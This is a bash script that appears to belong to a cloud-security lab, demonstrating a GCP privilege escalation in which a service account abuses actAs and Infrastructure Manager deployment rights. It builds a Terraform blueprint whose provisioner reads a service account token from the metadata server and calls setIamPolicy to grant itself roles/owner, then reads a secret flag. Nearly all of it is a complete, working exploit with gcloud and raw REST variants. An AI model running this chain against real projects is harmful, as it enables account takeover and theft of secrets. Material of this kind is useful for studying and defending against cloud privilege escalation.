#!/bin/bash

# Demo script for gcp-inframanager-001-iam-serviceaccountsactas+config-deploymentscreate
#
# Attack: starting_sa holds iam.serviceAccounts.actAs on target_sa (SA-scoped)
# plus config.deployments.create on the project (via minimal custom roles). It
# creates an Infrastructure Manager (Config v1) deployment that runs an
# attacker-staged Terraform configuration inside a Google-managed Cloud Build
# container authenticated AS target_sa.
#
# The attacker-staged Terraform contains a null_resource with a local-exec
# provisioner that runs inside that container at `terraform apply` time. The
# provisioner:
#   a. reads target_sa's OAuth2 access token from the Cloud Build GCE metadata
#      endpoint (reachable only from inside the container, never exposed to the
#      attacker), then
#   b. uses that token AS target_sa to call cloudresourcemanager
#      projects.getIamPolicy / projects.setIamPolicy, adding starting_sa to
#      roles/owner (reading the current policy first so existing bindings are
#      preserved).
#
# This is an ON-CONTAINER IAM mutation — the token never leaves the container,
# so NO attacker-controlled callback endpoint is required. The attack is fully
# self-contained.
#
# Win condition: after the deployment's Cloud Build apply runs the provisioner,
# starting_sa has roles/owner and reads the CTF flag using its own (newly
# elevated) credentials — no raw stolen token needed.
#
# Lab prerequisites (provisioned by Terraform, NOT attacker permissions):
#   - the Infrastructure Manager service agent
#     (service-PROJECT_NUMBER@gcp-sa-config.iam.gserviceaccount.com) holds
#     iam.serviceAccounts.actAs on target_sa (so it can launch the build as it)
#   - target_sa holds config.deployments.getState/updateState/getLock at project
#     level (the IM state-backend sidecar runs as target_sa)
#   - target_sa holds roles/storage.admin on the artifacts bucket
#
# Modes:
#   Default (gcloud): uses `gcloud infra-manager deployments apply` (async) and
#                     polls deployment state with `deployments describe`.
#   --api-only:       uses the raw Config v1 REST deployments.create endpoint via
#                     curl and polls the returned LRO operation.
#
# Credential model (no static SA keys):
#   Terraform granted YOUR ADC identity serviceAccountTokenCreator on starting_sa.
#   Both modes impersonate starting_sa via --impersonate-service-account.
#   The source upload (gsutil cp) is lab staging and runs as YOUR ADC (deployer).

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
DIM='\033[2m'

ATTACK_COMMANDS=()
USE_GCLOUD=true

for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
        *) echo -e "${RED}Unknown flag: $arg${NC}"; echo "Usage: $0 [--api-only]"; exit 1 ;;
    esac
done

show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

show_illustrative_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
}

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}GCP-INFRAMANAGER-001: Infrastructure Manager actAs IAM Mutation Demo${NC}"
if $USE_GCLOUD; then
    echo -e "${GREEN}Mode: gcloud (default)${NC}"
    echo "  Uses gcloud infra-manager deployments apply — clearest command sequence."
    echo "  Run with --api-only for the minimal raw Config v1 deployments.create version."
else
    echo -e "${GREEN}Mode: raw API (--api-only)${NC}"
    echo "  Uses the raw Config v1 deployments.create REST API — minimal permission surface."
fi
echo -e "${GREEN}========================================${NC}\n"

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

# Step 1: Retrieve scenario configuration from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd "$SCRIPT_DIR/../../../../../../../gcp"  # scenario dir -> gcp/ (terraform root)

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | \
    jq -r '.gcp_single_account_privesc_one_hop_to_admin_gcp_inframanager_001_iam_serviceaccountsactas_config_deploymentscreate.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output for gcp-inframanager-001${NC}"
    echo "Make sure you have deployed this scenario: plabs apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT"   | jq -r '.target_sa_email')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT"    | jq -r '.flag_secret_id')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.deployer_email')
REGION=$(echo "$MODULE_OUTPUT"            | jq -r '.region')
IM_LOCATION=$(echo "$MODULE_OUTPUT"       | jq -r '.im_location')
SOURCE_BUCKET=$(echo "$MODULE_OUTPUT"     | jq -r '.source_bucket')
ARTIFACTS_BUCKET=$(echo "$MODULE_OUTPUT"  | jq -r '.artifacts_bucket')
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)
[ -z "$PROJECT_ID" ] && PROJECT_ID=$(echo "$MODULE_OUTPUT" | jq -r '.project_id // empty')
RESOURCE_SUFFIX=$(terraform output -raw resource_suffix 2>/dev/null)

cd - > /dev/null

# IM location falls back to the scenario region if the module did not expose a
# dedicated im_location output.
[ -z "$IM_LOCATION" ] || [ "$IM_LOCATION" = "null" ] && IM_LOCATION="$REGION"

for var_name in STARTING_SA_EMAIL TARGET_SA_EMAIL FLAG_SECRET_ID PROJECT_ID IM_LOCATION SOURCE_BUCKET ARTIFACTS_BUCKET; do
    val="${!var_name}"
    if [ -z "$val" ] || [ "$val" = "null" ]; then
        echo -e "${RED}Error: Could not extract $var_name from Terraform output${NC}"
        exit 1
    fi
done

echo "Starting SA (no project role): $STARTING_SA_EMAIL"
echo "Target SA   (roles/owner):     $TARGET_SA_EMAIL"
echo "Deployer    (your ADC):        $DEPLOYER_EMAIL"
echo "IM location:                   $IM_LOCATION"
echo "Source bucket:                 $SOURCE_BUCKET"
echo "Artifacts bucket:              $ARTIFACTS_BUCKET"
echo "Project:                       $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Hard-fail if the active gcloud CLI account differs from the deployer who holds
# the impersonation grant — otherwise every --impersonate-service-account call fails.
CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ -n "$DEPLOYER_EMAIL" ] && [ "$DEPLOYER_EMAIL" != "null" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from the${NC}"
    echo -e "${RED}deployer account that provisioned the impersonation grant ($DEPLOYER_EMAIL).${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    echo -e "${RED}This sets both your gcloud CLI session and ADC to the same identity.${NC}"
    echo -e "${RED}Then re-run 'terraform apply' if the deployer identity changed.${NC}\n"
    exit 1
fi

# Deterministic, identifiable deployment name so cleanup_attack.sh can find it.
DEPLOYMENT_ID="pl-im001-pwn-${RESOURCE_SUFFIX:-demo}"

# Temp dir for the attacker Terraform config — cleaned up in the exit trap.
TF_DIR=$(mktemp -d)

cleanup_on_exit() {
    local EXIT_CODE=$?
    trap - EXIT INT TERM
    rm -rf "$TF_DIR"
    exit $EXIT_CODE
}
trap cleanup_on_exit EXIT INT TERM

echo -e "${YELLOW}Waiting for IAM bindings to propagate (15s)...${NC}"
sleep 15
echo -e "${GREEN}✓ Propagation wait complete${NC}\n"

# Step 2: Confirm we can act as starting_sa (token mint check) and that it
# cannot yet read the flag.
echo -e "${YELLOW}Step 2: Confirming starting SA identity and lack of project privilege${NC}"

echo -e "\n${DIM}Step 2a (illustrative — proving we act as the starting SA):${NC}"
show_illustrative_cmd "YOUR ADC (${DEPLOYER_EMAIL})" \
    "gcloud auth print-access-token --impersonate-service-account=$STARTING_SA_EMAIL"
# Retry the first impersonation: right after `plabs apply` the deployer's
# serviceAccountTokenCreator grant on starting_sa can take up to ~90s to
# propagate.
STARTING_SA_TOKEN=""
for attempt in $(seq 1 8); do
    STARTING_SA_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$STARTING_SA_TOKEN" ] && break
    if [ "$attempt" -eq 8 ]; then
        echo -e "${RED}✗ Could not mint token for starting SA after ~90s (check the deployer grant)${NC}"
        echo "The deployer ($DEPLOYER_EMAIL) needs roles/iam.serviceAccountTokenCreator on"
        echo "$STARTING_SA_EMAIL. If you just ran 'plabs apply', the grant may still be"
        echo "propagating — wait a moment and re-run."
        exit 1
    fi
    echo -e "${DIM}  Token mint denied (IAM grant still propagating) — retrying in 12s... ($((attempt * 12))s elapsed)${NC}"
    sleep 12
done

TOKEN_EMAIL=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${STARTING_SA_TOKEN}" \
    | jq -r '.email // empty')
unset STARTING_SA_TOKEN
if [ "$TOKEN_EMAIL" != "$STARTING_SA_EMAIL" ]; then
    echo -e "${RED}✗ Token does not belong to starting SA (got: ${TOKEN_EMAIL:-none})${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Acting as $STARTING_SA_EMAIL (identity confirmed via tokeninfo)${NC}"

echo -e "\n${DIM}Step 2b (baseline — starting SA has no project role):${NC}"
show_cmd "$STARTING_SA_EMAIL" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --impersonate-service-account=$STARTING_SA_EMAIL (expected: PERMISSION_DENIED)"
if gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
    echo -e "${YELLOW}Note: starting SA can already read the secret — the IAM mutation may have occurred already${NC}"
else
    echo -e "${GREEN}✓ Confirmed: starting SA cannot read the flag (no project role, as expected)${NC}"
fi
echo ""

# Step 3: Build the attacker Terraform config.
#
# main.tf contains a null_resource with a local-exec provisioner that runs
# inside the Cloud Build container (authenticated as target_sa) at apply time.
# The provisioner reads target_sa's token from the GCE metadata endpoint,
# reads the current project IAM policy, appends starting_sa to roles/owner
# (preserving existing bindings via a base64-embedded python3 helper so HCL
# heredoc indentation never mangles python whitespace), then setIamPolicy.
#
# Infrastructure Manager manages its own Terraform state and REJECTS a backend
# block in the blueprint ("blueprint invalid: found backend config in main.tf:
# expected none", confirmed on a live apply), so the generated main.tf declares
# NO terraform/backend block. IM's state backend runs as target_sa and uses
# config.deployments.getState/updateState/getLock for its own locking.
echo -e "${YELLOW}Step 3: Building the attacker Terraform config (on-container setIamPolicy as target_sa)${NC}"

# The blueprint is a single null_resource whose local-exec runs inside the IM
# Cloud Build container (authenticated as target_sa). It reads target_sa's token
# from the GCE metadata endpoint, reads the current project IAM policy, appends
# starting_sa to roles/owner (preserving all existing bindings + etag), then
# setIamPolicy. Uses jq, which IS present in IM's config-sdk-tf runner image;
# python3 and gcloud are NOT available in that image, so they must not be used.
echo -e "${YELLOW}Step 3: Building the attacker Terraform config (on-container setIamPolicy as target_sa)${NC}"

# Unquoted heredoc: ${PROJECT_ID}/${STARTING_SA_EMAIL} expand from bash now; every
# \$ stays literal for the generated Terraform/shell (evaluated at IM apply time).
cat > "$TF_DIR/main.tf" <<TFEOF
resource "null_resource" "pl_im001_pwn" {
  provisioner "local-exec" {
    interpreter = ["/bin/bash", "-c"]
    command     = <<-EOT
      set -e
      TOKEN=\$(curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" | jq -r '.access_token')
      CURRENT_POLICY=\$(curl -s -X POST -H "Authorization: Bearer \$TOKEN" -H "Content-Type: application/json" "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}:getIamPolicy")
      NEW_BODY=\$(printf '%s' "\$CURRENT_POLICY" | jq --arg m "serviceAccount:${STARTING_SA_EMAIL}" '(.bindings // []) as \$b | (if any(\$b[]; .role == "roles/owner") then (\$b | map(if .role == "roles/owner" then (.members = ((.members // []) + [\$m] | unique)) else . end)) else (\$b + [{"role": "roles/owner", "members": [\$m]}]) end) as \$nb | .bindings = \$nb | {policy: .}')
      curl -s -X POST -H "Authorization: Bearer \$TOKEN" -H "Content-Type: application/json" -d "\$NEW_BODY" "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}:setIamPolicy"
      echo "pl-im001: setIamPolicy call complete"
    EOT
  }
}
TFEOF

echo -e "${GREEN}✓ Built attacker main.tf (adds $STARTING_SA_EMAIL to roles/owner as target_sa)${NC}\n"

# Step 4: [OBSERVATION / lab staging] Upload the attacker Terraform to the GCS
# source bucket. This is lab staging (a prerequisite the scenario grants), so it
# runs as YOUR ADC (deployer), not as starting_sa, and is an observation step.
echo -e "${YELLOW}Step 4: Staging attacker Terraform in the GCS source bucket${NC}"
show_cmd "YOUR ADC (${DEPLOYER_EMAIL})" \
    "gsutil cp $TF_DIR/main.tf gs://$SOURCE_BUCKET/tf-poc/main.tf"
if gsutil cp "$TF_DIR/main.tf" "gs://$SOURCE_BUCKET/tf-poc/main.tf" 2>/dev/null; then
    echo -e "${GREEN}✓ Staged main.tf at gs://$SOURCE_BUCKET/tf-poc/main.tf${NC}\n"
else
    echo -e "${RED}✗ Failed to stage main.tf in the source bucket${NC}"
    echo "Check that your ADC ($DEPLOYER_EMAIL) can write to gs://$SOURCE_BUCKET/."
    exit 1
fi

# Step 5: [EXPLOIT] Create the Infrastructure Manager deployment as starting_sa,
# pinned to run as target_sa. IM launches a Cloud Build container authenticated
# as target_sa which runs our attacker Terraform (local-exec → setIamPolicy).
#
# NOTE: --worker-pool is intentionally NOT passed — doing so causes REVISION_FAILED.
# actAs is checked twice: at deployment create, and again by the IM service agent
# when it launches Cloud Build.
echo -e "${YELLOW}Step 5: [EXPLOIT] Creating Infrastructure Manager deployment pinned to target SA${NC}"

if $USE_GCLOUD; then
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud infra-manager deployments apply $DEPLOYMENT_ID --project=$PROJECT_ID --location=$IM_LOCATION --service-account=projects/$PROJECT_ID/serviceAccounts/$TARGET_SA_EMAIL --gcs-source=gs://$SOURCE_BUCKET/tf-poc --artifacts-gcs-bucket=gs://$ARTIFACTS_BUCKET/artifacts --impersonate-service-account=$STARTING_SA_EMAIL"

    if gcloud infra-manager deployments apply "$DEPLOYMENT_ID" \
            --project="$PROJECT_ID" \
            --location="$IM_LOCATION" \
            --service-account="projects/$PROJECT_ID/serviceAccounts/$TARGET_SA_EMAIL" \
            --gcs-source="gs://$SOURCE_BUCKET/tf-poc" \
            --artifacts-gcs-bucket="gs://$ARTIFACTS_BUCKET/artifacts" \
            --impersonate-service-account="$STARTING_SA_EMAIL" \
            --async \
            --quiet 2>/dev/null; then
        echo -e "${GREEN}✓ Submitted IM deployment create (async): $DEPLOYMENT_ID${NC}\n"
    else
        echo -e "${RED}✗ Failed to create IM deployment${NC}"
        echo "Check that starting_sa holds config.deployments.create and"
        echo "iam.serviceAccounts.actAs on target_sa. Also confirm the lab prerequisites:"
        echo "  - IM service agent holds actAs on target_sa"
        echo "  - target_sa holds config.deployments.getState/updateState/getLock on the project"
        echo "  - target_sa holds roles/storage.admin on gs://$ARTIFACTS_BUCKET"
        echo ""
        echo "Tip: run with --api-only to use the raw Config v1 REST API."
        exit 1
    fi
else
    # Raw API mode — minimal permissions, raw Config v1 deployments.create.
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    if [ -z "$ACCESS_TOKEN" ]; then
        echo -e "${RED}✗ Could not mint access token for $STARTING_SA_EMAIL${NC}"
        exit 1
    fi

    CREATE_BODY=$(jq -n \
        --arg sa "projects/$PROJECT_ID/serviceAccounts/$TARGET_SA_EMAIL" \
        --arg src "gs://$SOURCE_BUCKET/tf-poc" \
        --arg artifacts "gs://$ARTIFACTS_BUCKET/artifacts" \
        '{
          serviceAccount: $sa,
          artifactsGcsBucket: $artifacts,
          terraformBlueprint: { gcsSource: $src }
        }')

    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST 'https://config.googleapis.com/v1/projects/$PROJECT_ID/locations/$IM_LOCATION/deployments?deploymentId=$DEPLOYMENT_ID' -d '{serviceAccount=$TARGET_SA_EMAIL, terraformBlueprint.gcsSource=gs://$SOURCE_BUCKET/tf-poc, ...}' (config.deployments.create + iam.serviceAccounts.actAs)"

    CREATE_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d "$CREATE_BODY" \
        "https://config.googleapis.com/v1/projects/$PROJECT_ID/locations/$IM_LOCATION/deployments?deploymentId=$DEPLOYMENT_ID")

    CREATE_ERROR=$(echo "$CREATE_RESPONSE" | jq -r '.error.message // empty')
    OPERATION_NAME=$(echo "$CREATE_RESPONSE" | jq -r '.name // empty')

    if [ -n "$CREATE_ERROR" ]; then
        echo -e "${RED}✗ deployments.create failed: $CREATE_ERROR${NC}"
        echo "Response: $CREATE_RESPONSE"
        echo ""
        echo "If this is PERMISSION_DENIED, starting_sa lacks config.deployments.create"
        echo "or iam.serviceAccounts.actAs on target_sa."
        exit 1
    fi
    if [ -z "$OPERATION_NAME" ]; then
        echo -e "${RED}✗ deployments.create returned no operation name${NC}"
        echo "Response: $CREATE_RESPONSE"
        exit 1
    fi

    echo -e "${GREEN}✓ Submitted IM deployment create via raw API (operation: $OPERATION_NAME)${NC}"
    echo -e "${DIM}  Polling the create operation to DONE...${NC}"
    OP_DONE=false
    for i in $(seq 1 40); do
        sleep 10
        OP_RESPONSE=$(curl -s \
            -H "Authorization: Bearer $ACCESS_TOKEN" \
            "https://config.googleapis.com/v1/${OPERATION_NAME}")
        if [ "$(echo "$OP_RESPONSE" | jq -r '.done // false')" = "true" ]; then
            OP_ERR=$(echo "$OP_RESPONSE" | jq -r '.error.message // empty')
            if [ -n "$OP_ERR" ]; then
                echo -e "${RED}✗ deployment create operation failed: $OP_ERR${NC}"
                echo "Likely a missing lab prerequisite (IM service agent actAs on target_sa,"
                echo "target_sa config.deployments.getState/updateState/getLock, or"
                echo "target_sa roles/storage.admin on gs://$ARTIFACTS_BUCKET)."
                exit 1
            fi
            OP_DONE=true
            break
        fi
        echo "  Deployment create still in progress... ($((i * 10))s elapsed)"
    done
    if ! $OP_DONE; then
        echo -e "${RED}✗ Timed out waiting for the deployment create operation${NC}"
        exit 1
    fi
    echo -e "${GREEN}✓ Deployment create operation complete: $DEPLOYMENT_ID${NC}\n"
fi

# Step 6: Poll deployment state until ACTIVE (through CREATING / IN_PROGRESS).
# The local-exec provisioner runs during the Cloud Build terraform apply, so by
# the time the deployment reaches ACTIVE the on-container setIamPolicy has fired.
# IM + Cloud Build is slow — allow up to ~6 minutes.
echo -e "${YELLOW}Step 6: Waiting for the IM deployment to reach ACTIVE (IM + Cloud Build is slow)${NC}"

DEPLOY_STATE=""
for i in $(seq 1 40); do
    sleep 10
    if $USE_GCLOUD; then
        DEPLOY_STATE=$(gcloud infra-manager deployments describe "$DEPLOYMENT_ID" \
            --project="$PROJECT_ID" \
            --location="$IM_LOCATION" \
            --impersonate-service-account="$STARTING_SA_EMAIL" \
            --format="value(state)" 2>/dev/null)
    else
        DEPLOY_STATE=$(curl -s \
            -H "Authorization: Bearer $ACCESS_TOKEN" \
            "https://config.googleapis.com/v1/projects/$PROJECT_ID/locations/$IM_LOCATION/deployments/$DEPLOYMENT_ID" \
            | jq -r '.state // empty')
    fi

    if [ "$DEPLOY_STATE" = "ACTIVE" ]; then
        echo -e "${GREEN}✓ Deployment ACTIVE (ran attacker Terraform as $TARGET_SA_EMAIL)${NC}\n"
        break
    fi

    if [ "$DEPLOY_STATE" = "FAILED" ]; then
        echo -e "${RED}✗ Deployment reached FAILED state${NC}"
        echo -e "${YELLOW}Diagnostics — most common causes for this path:${NC}"
        echo "  - REVISION_FAILED: IM service agent lacks actAs on target_sa, OR"
        echo "    --worker-pool was passed (it must NOT be), OR the Cloud Build apply errored."
        echo "  - State-lock errors: target_sa lacks config.deployments.getState/updateState/getLock."
        echo "  - storage errors: target_sa lacks roles/storage.admin on gs://$ARTIFACTS_BUCKET."
        echo ""
        echo "Full deployment detail:"
        if $USE_GCLOUD; then
            gcloud infra-manager deployments describe "$DEPLOYMENT_ID" \
                --project="$PROJECT_ID" \
                --location="$IM_LOCATION" \
                --impersonate-service-account="$STARTING_SA_EMAIL" \
                --format="value(stateDetail,latestRevision)" 2>/dev/null
        else
            curl -s -H "Authorization: Bearer $ACCESS_TOKEN" \
                "https://config.googleapis.com/v1/projects/$PROJECT_ID/locations/$IM_LOCATION/deployments/$DEPLOYMENT_ID" \
                | jq -r '{state, stateDetail, latestRevision, errorCode: .errorCode}'
        fi
        exit 1
    fi

    if [ "$i" -eq 40 ]; then
        echo -e "${RED}✗ Deployment did not reach ACTIVE after ~400s (last state: ${DEPLOY_STATE:-UNKNOWN})${NC}"
        echo "IM + Cloud Build can be slow; inspect the deployment manually:"
        echo "  gcloud infra-manager deployments describe $DEPLOYMENT_ID --location=$IM_LOCATION --project=$PROJECT_ID"
        exit 1
    fi
    echo "  Deployment state: ${DEPLOY_STATE:-UNKNOWN} ($((i * 10))s elapsed)..."
done

# Step 7: Confirm the on-container IAM mutation landed — poll project IAM for
# starting_sa in roles/owner. Observation: read with the deployer ADC.
echo -e "${YELLOW}Step 7: Confirming starting_sa was granted roles/owner (on-container IAM mutation)${NC}"
show_cmd "YOUR ADC (${DEPLOYER_EMAIL})" \
    "gcloud projects get-iam-policy $PROJECT_ID --format=json | jq '.bindings[] | select(.role==\"roles/owner\")'"

OWNER_CONFIRMED=false
for i in $(seq 1 12); do
    POLICY_CHECK=$(gcloud projects get-iam-policy "$PROJECT_ID" --format=json 2>/dev/null | \
        jq -r --arg sa "serviceAccount:${STARTING_SA_EMAIL}" \
            '.bindings[] | select(.role == "roles/owner") | .members[] | select(. == $sa)' 2>/dev/null)
    if [ -n "$POLICY_CHECK" ]; then
        OWNER_CONFIRMED=true
        break
    fi
    echo "  Waiting for the on-container IAM mutation to land... ($((i * 10))s elapsed)"
    sleep 10
done

if $OWNER_CONFIRMED; then
    echo -e "${GREEN}✓ starting_sa ($STARTING_SA_EMAIL) now has roles/owner on project $PROJECT_ID${NC}\n"
else
    echo -e "${YELLOW}Note: owner binding not visible after ~120s — will try reading the flag anyway${NC}\n"
fi

# Step 8: [THE ATTACK] Read the CTF flag as starting_sa with its own newly
# elevated credentials.
echo -e "${YELLOW}Step 8: [EXPLOIT] Reading the CTF flag as starting_sa (now roles/owner)${NC}"
show_attack_cmd "$STARTING_SA_EMAIL (roles/owner — just granted by the on-container provisioner)" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"

FLAG_VALUE=""
for RETRY in 1 2 3 4 5; do
    FLAG_VALUE=$(gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$FLAG_VALUE" ] && break
    echo "  Retrying flag read (IAM may still be propagating)... retry $RETRY"
    sleep 15
done

if [ -z "$FLAG_VALUE" ]; then
    echo -e "${RED}✗ Could not read flag as starting_sa after several attempts${NC}"
    echo "The on-container IAM mutation may not have fired. Inspect the deployment's"
    echo "Cloud Build logs (the provisioner runs during terraform apply):"
    echo "  gcloud infra-manager deployments describe $DEPLOYMENT_ID --location=$IM_LOCATION --project=$PROJECT_ID"
    exit 1
fi

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. ADC identity ($DEPLOYER_EMAIL) acted as $STARTING_SA_EMAIL, which used its"
echo "   config.deployments.create + actAs grant on $TARGET_SA_EMAIL to create an"
echo "   Infrastructure Manager deployment pinned to run as $TARGET_SA_EMAIL"
echo "2. IM launched a Cloud Build container as $TARGET_SA_EMAIL and ran the attacker's"
echo "   Terraform; a local-exec provisioner read target_sa's token from the container's"
echo "   metadata endpoint and called projects.setIamPolicy AS target_sa (token never left"
echo "   the container)"
echo "3. The setIamPolicy call added $STARTING_SA_EMAIL to roles/owner"
echo "4. starting_sa read the CTF flag using its own (newly elevated) credentials"
echo ""
echo -e "${YELLOW}Why self-contained:${NC}"
echo "   The attacker never receives target_sa's token — the IAM mutation happens"
echo "   inside the Cloud Build container. No attacker-controlled callback endpoint is required."

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_SA_EMAIL"
echo "    -> (config.deployments.create + iam.serviceAccounts.actAs on target_sa — THE VULNERABILITY)"
echo "    -> creates IM deployment $DEPLOYMENT_ID running attacker Terraform as $TARGET_SA_EMAIL"
echo "    -> local-exec reads target_sa token from the Cloud Build metadata endpoint"
echo "    -> setIamPolicy (as target_sa) adds $STARTING_SA_EMAIL to roles/owner"
echo "    -> (roles/owner on project $PROJECT_ID)"
echo "    -> CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

if $USE_GCLOUD; then
    echo -e "\n${YELLOW}Note on gcloud vs. raw API permissions:${NC}"
    echo "  This demo used 'gcloud infra-manager deployments apply', the natural attacker tool."
    echo ""
    echo "  Required even with the raw Config v1 API (im_deploy_req role):"
    echo "    config.deployments.create    — create the deployment running as target_sa"
    echo "    iam.serviceAccounts.actAs    — pin the deployment to target_sa"
    echo ""
    echo "  Demo mechanics + gcloud-only overhead (im_deploy_help role, not the core technique):"
    echo "    config.deployments.get        — poll deployment state to ACTIVE"
    echo "    resourcemanager.projects.get  — gcloud calls Projects.Get; not needed with the raw API"
    echo ""
    echo "  To see the attack with only the true minimum permissions, run:"
    echo -e "  ${CYAN}\$ ./demo_attack.sh --api-only${NC}"
fi

echo -e "\n${YELLOW}To clean up:${NC} ./cleanup_attack.sh"
echo ""

touch "$SCRIPT_DIR/.demo_active"
